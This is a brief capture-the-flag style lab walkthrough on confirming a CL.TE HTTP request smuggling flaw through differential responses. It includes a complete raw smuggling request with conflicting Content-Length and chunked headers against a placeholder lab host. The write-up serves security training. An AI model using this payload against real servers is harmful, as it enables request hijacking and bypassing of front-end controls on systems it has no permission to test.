# HTTP request smuggling, confirming a CL.TE vulnerability via differential responses

## 1. Lab Overview

The front-end does not support chunked encoding, while the back-end does. This parser difference can be confirmed by smuggling a request that causes a later request for `/404` to produce a differential response.

## 2. Objective

Use a CL.TE probe to establish that the front-end and back-end disagree about where the first request ends.

## 3. Walkthrough

### Prepare the differential probe

Send a request to `/` to Repeater, switch to HTTP/1.1, and disable automatic content-length updates.

![Initial CL.TE differential request](img/1.png)

### Smuggle a request for `/404`

Use chunked framing for the back-end while keeping a content length that leaves the second request queued:

```http
POST / HTTP/1.1
Host: YOUR-LAB-ID.web-security-academy.net
Content-Length: 49
Transfer-Encoding: chunked

e
q=smuggling&x=
0

GET /404 HTTP/1.1
Foo: x
```
The back-end receives the smuggled `/404` request and returns the differential 404 response.

![CL.TE differential response](img/2.png)
